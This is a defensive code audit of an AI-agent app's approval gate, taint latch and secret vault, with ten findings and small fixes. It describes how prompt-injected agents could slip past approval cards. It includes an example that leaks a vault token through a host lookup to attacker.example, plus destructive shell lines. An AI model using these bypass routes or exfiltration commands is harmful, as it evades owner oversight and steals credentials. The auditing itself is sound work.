# Tabs audit: approval gate, autonomy modes, taint, secrets

Checkout: `/Users/natejly/Desktop/personal-agent/wt-graph` at `fcaede318` (origin/build, 2026-12-13).
Method: read-only. Code read and call paths followed by hand (`rg`, `sed`, `git log/show/diff`). No tests, builds or app runs, so every finding below is from reading code, not from a reproduction.
Open PRs #1512, #1513, #1517, #1518, #1519: none of them touches a file named in a finding (`git diff --stat origin/build...origin/<branch>` on those paths is empty), so none of these is already fixed.

Paths are relative to the Tabs checkout.

## Findings

### gate-autonomy-01 (high, security): Skip permissions hands camera, microphone and location to any page in a Bot's browser

- File: `packages/server/src/plugins/boathouse-browser/permission.ts:36` (the `ctx.gate.ask` call, with `skip: false` removed), decided in `packages/server/src/approvals.ts:409-421`.
- This is an accepted owner decision: commit `9e4264914` (2026-11-30, "Skip: no cards for anything but the hard floors, on every turn source") lists "browser site permissions" among what Skip waives, and `permission.test.ts` "an always-allow browser mode does not waive the card; the Bot's Skip does" pins it. I am reporting it because it is dangerous.
- Scenario: a Bot has Skip permissions on. It opens a page (the owner asked for research, or a routine did). The page calls `getUserMedia`. Desktop main (`packages/desktop/src/main/sitePermsMain.ts:87`) asks the server; `askPermission` calls the gate with `strict: true` and no `skip`, so the gate reads the Bot's Skip flag, `skipFloor('browser_permission', ...)` returns nothing, and the answer is `{ allow: true }` with no card. `osAllows` then passes whenever macOS already granted Tabs the device (it has, if the owner ever used dictation or a call), and it never checks location at all. A remote page now has the owner's live microphone or camera with no tap from anyone. The Skip dialog says the Bot will "write files, run commands and use your accounts"; it says nothing about cameras or microphones.
- The doc comment at `permission.ts:17-18` still says "strict: Skip permissions and the surface's mode cannot waive it", which is no longer true.
- Why tests miss it: the test asserts this behaviour as intended.
- Smallest fix: pass `skip: false` again in `permission.ts` (one word), and fix the comment. If the owner really wants Skip to cover it, add it to the Skip dialog copy.
- Confidence: high (path read end to end; the test asserts the same outcome).

### gate-autonomy-02 (high, ux): the Skip consent dialog says routines and background runs still ask; they do not

- File: `packages/desktop/src/renderer/src/lib/composerMode.ts:20` (`SKIP_CONFIRM_COPY`). Same sentence in `ios/BoathouseKit/Sources/BoathouseKit/Parity.swift:333` and `clients/browser-extension/sidepanel.js:567`. The doc comment on the field, `packages/protocol/src/index.ts:543`, also says unattended turns still ask and that Skip is cleared by a new chat and on server start.
- Enforcement: `packages/server/src/feel.ts:510` `skipSource = () => true`; `approvals.ts:409-421` waives every non-floor card for every source. `skipnocards.test.ts` pins "whoever started the turn (user, woken task, routine, heartbeat, Bot-to-Bot) and tainted or not", including `host_shell rm -rf ~/x` with no card on a tainted routine turn.
- Scenario: the owner turns Skip on for a Bot that also has a mail-triggered routine, having read "Routines and background runs still ask." A routine run (which starts tainted, `loop.ts:1019`) then runs shell commands on the Mac, deletes files and force-pushes with no card. Behaviour changed in `9e4264914`; the dialog text was edited the next day for GitHub actions but this sentence was left.
- Why tests miss it: `skip-ui-copy.test.ts` checks the prompt line and the audit rows, not the dialog text against the gate.
- Smallest fix: replace the sentence in the three clients with what is true ("This also covers routines, background runs and Bot-to-Bot work") and correct the protocol comment.
- Confidence: high.

### gate-autonomy-03 (medium, security): taint from an awaited worker, a tainted Library document or a sourced memory never reaches the chat latch

- File: `packages/server/src/tools/task.ts:195`; same gap at `packages/server/src/tools/documents.ts:73` and `packages/server/src/snapshot.ts:307` (`taintFromResult`).
- These three sites set `turn.tainted` and `turn.sources` but never add to `turn.chat`. Every other taint site does (`loop.ts:1863`, `tools/output.ts:39`, `plugins/computer/tools.ts:58`, `plugins/mac/tools.ts:106`, `plugins/claude-code/tools.ts:64`), and a worker result that arrives as a message does too (`loop.ts:1503`, "a hand-off from a tainted worker taints the chat like a read does").
- Scenario: turn 1, the Bot starts a foreground worker with `task`; the worker reads a hostile page and its answer comes back inline. The turn is tainted, so this turn's gates work. Turn 2 (owner: "ok, carry on"): `chatPrior` is false because nothing was written to `chattaint:<session>` (`loop.ts:1441`). The injected text is still in context, but `web_fetch` POST, `box_shell curl ...`, `vault_http` and the Claude Code tools (all `outboundWhenTainted`) are no longer forced to ask (`loop.ts:1890`, `2012`), and memory treats the turn as clean (`plugins/memory/facts.ts:77`). Had the Bot read the same page itself, or had the worker run in the background, turn 2 would ask.
- Why tests miss it: the latch tests (`gatecore.test.ts`, `onechat.test.ts`, `botmsg.taintlatch.test.ts`) taint through a plugin's static `untrusted` tool or a hand-off message; none awaits a worker inline, reads a tainted document or recalls a sourced note and then checks the next turn.
- Smallest fix: add `c.turn.chat?.add(s)` beside `c.turn.sources.add(s)` at the three sites (for `taintFromResult`, widen the `Pick` to include `chat`).
- Confidence: medium-high.

### gate-autonomy-04 (medium, security): "Always approve in this chat" on a wrapper program covers any command

- File: `packages/server/src/chatrules.ts:37` (falls through to line 39).
- `RISKY_PROG` (line 9) and `NEVER` (line 11) do not contain `time`, `timeout`, `nice`, `nohup`, `command`, `builtin`, `ionice`, `busybox`, `xcrun`, `caffeinate`, `stdbuf`. `destructive.ts:58` knows the first nine as wrappers (`WRAP`), but `scopeFor` never unwraps, so the rule pattern is the wrapper itself.
- Scenario: in Ask first, the owner approves `time pnpm test` with "Always approve in this chat". The stored rule is `box_shell: time*`. Later in that chat `time python3 -c '...'`, `time node x.js` or `timeout 60 rm notes.txt` matches the same pattern and runs with `approval_skipped{reason:'chat-rule'}`, although `python3`, `node` and `rm` are excluded by name precisely because "a rule on the program would cover anything". Works on `host_shell` too. A tainted call that matches the shell egress regex is still forced, but that regex is a substring list (`plugins/computer/tools.ts:32`) that `python3 -c "import socket..."` does not hit.
- Why tests miss it: `chatrules.test.ts` lists about sixty risky shapes; none starts with a wrapper.
- Smallest fix: in `scopeFor`, run the existing `unwrap()` from `destructive.ts` on `argv[0]` before reading `prog` (or return `undefined` when `prog` is in `WRAP`), and add `caffeinate stdbuf watch php lua Rscript` to the sets.
- Confidence: high for the wrappers (read both lists and the match code); not run.

### gate-autonomy-05 (medium, security): a "use without asking" secret ignores the chat's taint latch

- File: `packages/server/src/plugins/vault/resolve.ts:147`.
- `const ask = !s.useWithoutAsking || turn.tainted || call.isChild || touchid` looks only at this turn. Shell tools accept placeholders (`plugins/computer/tools.ts:50`, `plugins/mac/tools.ts:98`, `vault: {}`), and a secret usable in a shell has no site limit by construction (`resolve.ts:60-64`).
- Scenario: the owner saved `github_token` for `box_shell` with "use without asking". Turn 1 reads a hostile page: the vault card appears, as designed. Turn 2 in the same chat: `turn.tainted` is false, so `box_shell: host {{vault:github_token}}.attacker.example` (or any command the egress regex does not name) substitutes the secret with no vault card and, at the default High level, no shell card. With Skip on, even `curl` gets no card, because the vault floor is only reached through `approve()`.
- Why tests miss it: `vault.test.ts:150` covers `turn.tainted` and subagents only.
- Smallest fix: `|| turn.chatPrior` in that line.
- Confidence: medium-high.

### gate-autonomy-06 (medium, bug): at the next boot, approved calls that were cancelled are rewritten as "outcome unknown", and cards with no tool row get a false audit event

- File: `packages/server/src/approvals.ts:777`.
- In normal operation an approved owner-turn card moves its `approval_resume` row to `consumed` (`approvals.ts:751`) and nothing closes the row when the call ends. At the next start `recover()` treats every `consumed` row whose tool card is not `done`, `error` or `denied` as a call the restart interrupted.
- Scenario A: the owner approves a long shell command, then presses Stop. The tool card ends `cancelled` (`loop.ts:2183`). Days later Tabs restarts: `recover()` overwrites that card with `status: 'error'`, a new `endedAt` and "The owner approved this call, but the server restarted while it was running, so it is not known whether it finished", and logs `approval_outcome_unknown`. Both are false.
- Scenario B: cards with no tool entry. Claude Code session cards (`plugins/claude-code/prompts.ts:273`, `toolEntryId: uid()`) and browser permission cards (`permission.ts:34`, `toolEntryId: ''`) meet the owner-turn main-chat test at `approvals.ts:535`, so each approved one writes a false `approval_outcome_unknown` audit row at the next boot.
- Scenario C: a shell card approved, then a vault card pending on the same tool call at the crash: the tool card (`pending_approval`) is marked outcome unknown although nothing ran, and the shell command is asked a second time on replay.
- Why tests miss it: no test references `OUTCOME_UNKNOWN` or `approval_outcome_unknown`; `boot.test.ts:83` stops at asserting the row is `consumed`.
- Smallest fix: flip the test to the positive case: only when `tool?.body.kind === 'tool_call' && tool.body.status === 'running'` write the unknown outcome; otherwise just close the row.
- Confidence: high for A and B.

### gate-autonomy-07 (low, security): a code-only link token can deny every pending card and write trust rules

- File: `packages/server/src/plugins/claude-code/index.ts:85` (`'/api/approvals/'` in `principalScopes.code`).
- The prefix is there so a linked server can relay `/api/approvals/:id/resolve` (`peers.test.ts:22`). It also admits `POST /api/approvals/deny-all` (`http.ts:399`, denies every pending card of every Bot, recorded as the owner's own denial) and `POST /api/approvals/:id/rule` (`http.ts:401`; `denyNonOwner` passes because an owner-grant link is `kind: 'owner'`, `plugins/devices/index.ts:383`), which appends to `autoReview.allowInstructions`. A resolve with `always` from that token also writes a standing tool grant.
- Why tests miss it: the scope test checks that resolve is reachable, not that the rest is not.
- Smallest fix: narrow the scope so only `/api/approvals/<id>/resolve` matches (a small regex list in `scopeAllows`), or check `principal.scope` in `deny-all` and `rule`.
- Confidence: medium (did not trace how often code-only links are used).

### gate-autonomy-08 (low, ux): a card restored after a restart still offers Always buttons that fail

- File: `packages/server/src/approvals.ts:851`.
- `revive()` restores the waiter without `scope`, `grant` or `remember`, but leaves the stored card body alone, so the desktop still draws "Always approve in this chat" and "Always allow" (`ApprovalCardView.tsx:486`, `lib/vault.ts:7`). Clicking either returns 400 ("This request cannot be always-approved in this chat"), and the card stays pending.
- Why tests miss it: `boot.test.ts:83` answers the restored card with allow-once only.
- Smallest fix: in `revive()`, `ctx.tx.update(rec.entryId, { chatScope: undefined, grant: undefined, remember: undefined })`.
- Confidence: medium-high.

### gate-autonomy-09 (low, ux): iOS shows "Make this a rule" but the server refuses it from a phone

- File: `ios/BoathouseKit/Sources/BoathouseKit/ApprovalButtons.swift:27` (and line 30 for expired cards).
- `POST /api/approvals/:id/rule` is owner-only (`packages/server/src/http.ts:402`, "writes autoReview"). A normally paired phone is `kind: 'device'`, so the button always answers 403 "Only the home device can do that".
- Why tests miss it: `ApprovalButtonsTests.swift` asserts the button is offered; no test calls the route as a device.
- Smallest fix: drop `.makeRule` from the iOS table (the server rule is the right one).
- Confidence: medium (iOS pairing as owner-grant would work, that is not the default).

### gate-autonomy-10 (low, perf): every boot parses every approval ever recorded

- File: `packages/server/src/approvals.ts:804`.
- `this.coll.list()` reads and `JSON.parse`s the whole `approvals` collection (one row per card, each with a rule string up to 1000 characters); nothing ever deletes from it. Startup cost grows with the life of the install.
- Why tests miss it: tests start from an empty database.
- Smallest fix: select only what the loop needs, `WHERE json_extract(data,'$.status') IN ('pending','approved')`.
- Confidence: medium (not measured).

## Checked and found sound

- HTTP resolve requires the card's `actionHash` (400 without, 409 on mismatch); input is re-hashed at resolve and again right before the call runs; an edit is re-validated and re-hashed.
- Expiry is checked against the clock in `resolve()`, not only by timer; Touch ID cards cannot be edited, always-allowed, swept, or approved unattended; the nonce lives in memory only.
- `finish()` is one transaction and the first resolution wins; `preApproved()` moves approved to consumed in one UPDATE and re-checks hash and halt, so a restored approval runs at most once.
- A paired device's "Always" is downgraded to allow-once and audited; devices cannot change trust settings, Skip, or auto mode (`AGENT_OWNER_FIELDS`, PUT `/api/settings`).
- Stop all: halt, deny all, interrupt, deny again, drop approved-but-unreplayed cards.
- Skip floors that remain (send, payment, `vault_*`) hold on every source; `skipApproval` is limited to two built-in plugins at boot and the iMessage allow-list check uses server-built fields.
- Auto classifier fails closed, never caches tainted or unattended verdicts, and floors or owner rules never reach it; an unattended unsure verdict skips the step.
- Vault: placeholders in the host part are refused, redirects are re-checked per hop, site limits block tools that cannot name a site, reveal needs the owner plus a one-shot Touch ID proof, enrolment needs the real owner token on loopback.
- Plugin scope proxy keeps `ctx.approvals` kernel-only and blocks safety-key writes; plugin routes outside `/api` (`/mcp`, `/capture`, `/claude-code-hook/:id`, `/open`, `/pair/complete`) are public routes that authenticate themselves, and scoped tokens are refused on sockets.
- `deviceGuard` (plan too long for a phone) is not lost on restart in practice: the only cards that carry it have a random `tool_use_id` and are never revived.
- Routine runs holding a card are bounded by the 12 hour wall cap; attended cards expire at 12 hours.
- Audit `scrub` is key- and shape-based; `secrets.ts` is AES-256-GCM and refuses a damaged key.

## Not covered

- Nothing was executed: no unit tests, no app, no model calls. Findings are unreproduced readings of code.
- `docs/HARDENING.md` and `docs/autonomy-audit.md` were read in part; `docs/security/{secrets-audit,sessions,deps,extension-review}-2026-10-29.md` were not read. `docs/security/approvals-2026-10-29.md` is stale on unattended expiry (says 10 minutes) and restart (says everything pending is denied).
- Claude Code's own permission policy (`plugins/claude-code/policy.ts`, the auto-approval ladder in `prompts.ts`, `outside.ts`, `browsermcp.ts`, `delegate.ts`) was read only where it calls the gate.
- Bot computer command policy (`plugins/botcomputer/policy.ts`, `exec.ts` queue) was read once, not audited.
- Streaming redaction (`redactStreaming`, `redactWindow`), log redaction end to end, and the bodies of `secrets*.test.ts`, `redact.test.ts`, `ownergate.test.ts`, `routeclass.test.ts`, `approvals-edit/inline/integrity.test.ts` were not read in full.
- Touch ID on the Electron side, `plugins/vault/present.ts`, heartbeat card handling, crew thread gates and `tools/output.ts` spill handling were not traced.
- Auto classifier quality (false allows on real inputs) needs an eval with a model; not assessed.
- iOS and the browser extension were only searched for the copy and button table.
- The code graph was not queried; call paths were followed by search.
